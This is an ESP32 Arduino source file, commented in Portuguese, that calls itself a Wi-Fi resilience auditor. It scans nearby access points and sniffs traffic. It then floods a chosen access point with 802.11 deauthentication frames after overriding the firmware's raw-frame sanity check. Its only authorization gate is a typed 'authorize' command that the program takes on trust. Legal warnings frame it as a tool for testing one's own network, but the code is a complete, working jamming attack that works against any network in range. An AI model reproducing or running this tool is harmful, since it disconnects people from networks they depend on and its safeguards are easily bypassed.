/*
 * ESP32 Wi-Fi Resilience Auditor
 * -------------------------------
 * Ferramenta educacional/defensiva para avaliar a resiliencia da SUA PROPRIA
 * rede Wi-Fi contra ataques de deauthentication (IEEE 802.11).
 *
 * Funcoes:
 *   - Scan de pontos de acesso (APs) proximos
 *   - Sniffer em modo promiscuo (conta pacotes por canal / detecta estacoes)
 *   - Emissao controlada de frames de deauth contra um AP previamente
 *     selecionado, SOMENTE apos autorizacao explicita do operador
 *
 * USO LEGAL: ver docs/LEGAL.md. So opere contra redes que voce possui ou para
 * as quais tem autorizacao por escrito. Interferir em redes de terceiros e
 * ilegal (no Brasil, regulado pela ANATEL / Lei 9.472/97).
 *
 * Licenca: MIT (ver LICENSE).
 */

#include <Arduino.h>
#include <WiFi.h>
#include "esp_wifi.h"

// ---------------------------------------------------------------------------
// Bypass do sanity-check interno que bloqueia a injecao de frames crus.
// O core do ESP32 rejeita alguns subtipos (incl. deauth) em esp_wifi_80211_tx.
// Reimplementar esta funcao fraca faz o TX cru passar. Isso e exatamente o que
// torna a ferramenta capaz de transmitir deauth -- use com responsabilidade.
// ---------------------------------------------------------------------------
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// ---------------------------------------------------------------------------
// Estado global
// ---------------------------------------------------------------------------
struct ApInfo {
  String ssid;
  uint8_t bssid[6];
  int32_t channel;
  int32_t rssi;
};

static const int MAX_APS = 48;
static ApInfo g_aps[MAX_APS];
static int    g_apCount = 0;

static int   g_selected  = -1;      // indice do AP alvo
static bool  g_authorized = false;  // gate de seguranca
static bool  g_attacking  = false;  // deauth em andamento
static bool  g_sniffing   = false;

static volatile uint32_t g_pktCount = 0;  // pacotes vistos pelo sniffer
static uint32_t g_lastStatsMs = 0;

// Frame de deauth (802.11). Enderecos preenchidos a partir do AP alvo.
static uint8_t g_deauthFrame[26] = {
  /* 0  */ 0xC0, 0x00,                         // Frame Control: type=mgmt, subtype=deauth
  /* 2  */ 0x00, 0x00,                         // Duration
  /* 4  */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (broadcast por padrao)
  /* 10 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (BSSID do AP)
  /* 16 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID
  /* 22 */ 0x00, 0x00,                         // Sequence
  /* 24 */ 0x01, 0x00                          // Reason code (1 = unspecified)
};

// ---------------------------------------------------------------------------
// Utilitarios
// ---------------------------------------------------------------------------
static String macToStr(const uint8_t *m) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(buf);
}

// Callback do modo promiscuo: apenas contabiliza trafego.
static void snifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  (void)buf; (void)type;
  g_pktCount++;
}

static void stopAllRadioModes() {
  esp_wifi_set_promiscuous(false);
  g_sniffing = false;
  g_attacking = false;
}

// ---------------------------------------------------------------------------
// Comandos
// ---------------------------------------------------------------------------
static void doScan() {
  stopAllRadioModes();
  Serial.println(F("\n[scan] procurando redes..."));
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  int n = WiFi.scanNetworks(false /*async*/, true /*show hidden*/);
  g_apCount = (n > MAX_APS) ? MAX_APS : (n < 0 ? 0 : n);

  Serial.printf("\n  #  %-20s %-18s CH  RSSI\n", "SSID", "BSSID");
  Serial.println(F("  ---------------------------------------------------------"));
  for (int i = 0; i < g_apCount; i++) {
    g_aps[i].ssid    = WiFi.SSID(i);
    g_aps[i].channel = WiFi.channel(i);
    g_aps[i].rssi    = WiFi.RSSI(i);
    memcpy(g_aps[i].bssid, WiFi.BSSID(i), 6);

    Serial.printf("  %2d  %-20s %-18s %2d  %d\n",
                  i,
                  g_aps[i].ssid.length() ? g_aps[i].ssid.c_str() : "<hidden>",
                  macToStr(g_aps[i].bssid).c_str(),
                  (int)g_aps[i].channel,
                  (int)g_aps[i].rssi);
  }
  Serial.printf("\n[scan] %d rede(s). Use 'select <#>' para escolher o alvo.\n", g_apCount);
  WiFi.scanDelete();
}

static void doSelect(int idx) {
  if (idx < 0 || idx >= g_apCount) {
    Serial.println(F("[select] indice invalido. Rode 'scan' primeiro."));
    return;
  }
  g_selected = idx;
  // Preenche enderecos do frame de deauth com o BSSID do alvo.
  memcpy(&g_deauthFrame[10], g_aps[idx].bssid, 6); // source
  memcpy(&g_deauthFrame[16], g_aps[idx].bssid, 6); // bssid
  Serial.printf("[select] alvo = #%d  %s  (%s)  canal %d\n",
                idx,
                g_aps[idx].ssid.length() ? g_aps[idx].ssid.c_str() : "<hidden>",
                macToStr(g_aps[idx].bssid).c_str(),
                (int)g_aps[idx].channel);
}

static void doSniff() {
  stopAllRadioModes();
  Serial.println(F("[sniff] modo promiscuo ligado. 'stop' para encerrar."));
  WiFi.mode(WIFI_STA);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  if (g_selected >= 0) {
    esp_wifi_set_channel((uint8_t)g_aps[g_selected].channel, WIFI_SECOND_CHAN_NONE);
    Serial.printf("[sniff] fixado no canal %d (do alvo)\n", (int)g_aps[g_selected].channel);
  }
  g_pktCount = 0;
  g_lastStatsMs = millis();
  g_sniffing = true;
}

static void doDeauthStart() {
  if (g_selected < 0) {
    Serial.println(F("[deauth] nenhum alvo. Rode 'scan' e 'select <#>'."));
    return;
  }
  if (!g_authorized) {
    Serial.println(F("[deauth] BLOQUEADO. Digite 'authorize' para confirmar que"));
    Serial.println(F("         voce e dono/autorizado nesta rede antes de transmitir."));
    return;
  }
  stopAllRadioModes();
  WiFi.mode(WIFI_STA);
  esp_wifi_set_promiscuous(true); // necessario para TX cru
  esp_wifi_set_channel((uint8_t)g_aps[g_selected].channel, WIFI_SECOND_CHAN_NONE);
  g_attacking = true;
  Serial.printf("[deauth] emitindo contra %s (%s) canal %d. 'stop' para parar.\n",
                g_aps[g_selected].ssid.c_str(),
                macToStr(g_aps[g_selected].bssid).c_str(),
                (int)g_aps[g_selected].channel);
}

static void doStop() {
  stopAllRadioModes();
  Serial.println(F("[stop] radio ocioso."));
}

static void doStatus() {
  Serial.println(F("\n--- status ---"));
  Serial.printf("  autorizado : %s\n", g_authorized ? "SIM" : "nao");
  Serial.printf("  sniffing   : %s\n", g_sniffing ? "sim" : "nao");
  Serial.printf("  atacando   : %s\n", g_attacking ? "sim" : "nao");
  if (g_selected >= 0) {
    Serial.printf("  alvo       : #%d %s (%s) ch %d\n",
                  g_selected,
                  g_aps[g_selected].ssid.c_str(),
                  macToStr(g_aps[g_selected].bssid).c_str(),
                  (int)g_aps[g_selected].channel);
  } else {
    Serial.println(F("  alvo       : nenhum"));
  }
  Serial.println(F("---------------\n"));
}

static void printHelp() {
  Serial.println(F(
    "\n=== ESP32 Wi-Fi Resilience Auditor ===\n"
    "Comandos:\n"
    "  scan            lista APs proximos\n"
    "  select <#>      escolhe o AP alvo pelo indice do scan\n"
    "  sniff           liga o sniffer (conta trafego no canal do alvo)\n"
    "  authorize       confirma que voce e dono/autorizado (libera deauth)\n"
    "  deauth          inicia a emissao de deauth contra o alvo\n"
    "  stop            para sniff/deauth\n"
    "  status          mostra o estado atual\n"
    "  help            esta ajuda\n"
    "\nUSE SOMENTE EM REDE PROPRIA OU COM AUTORIZACAO POR ESCRITO.\n"));
}

// ---------------------------------------------------------------------------
// Loop de comandos (serial)
// ---------------------------------------------------------------------------
static void handleLine(String line) {
  line.trim();
  if (line.length() == 0) return;

  if (line.equalsIgnoreCase("scan"))            doScan();
  else if (line.startsWith("select"))           doSelect(line.substring(6).toInt());
  else if (line.equalsIgnoreCase("sniff"))      doSniff();
  else if (line.equalsIgnoreCase("authorize")) {
    g_authorized = true;
    Serial.println(F("[authorize] confirmado. Voce declarou ser dono/autorizado."));
  }
  else if (line.equalsIgnoreCase("deauth"))     doDeauthStart();
  else if (line.equalsIgnoreCase("stop"))       doStop();
  else if (line.equalsIgnoreCase("status"))     doStatus();
  else if (line.equalsIgnoreCase("help"))       printHelp();
  else Serial.printf("[?] comando desconhecido: '%s' (digite 'help')\n", line.c_str());
}

void setup() {
  Serial.begin(115200);
  delay(300);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  printHelp();
}

void loop() {
  // Le comandos da serial
  static String buf;
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') { handleLine(buf); buf = ""; }
    else buf += c;
  }

  // Emissao de deauth (se ativa)
  if (g_attacking && g_selected >= 0) {
    // broadcast + direcionado ao BSSID; algumas STAs so respeitam um deles
    esp_wifi_80211_tx(WIFI_IF_STA, g_deauthFrame, sizeof(g_deauthFrame), false);
    delay(1); // ~1k frames/s; nao sature o radio
  }

  // Estatisticas do sniffer a cada 1s
  if (g_sniffing && millis() - g_lastStatsMs >= 1000) {
    Serial.printf("[sniff] %u pkt/s\n", (unsigned)g_pktCount);
    g_pktCount = 0;
    g_lastStatsMs = millis();
  }
}
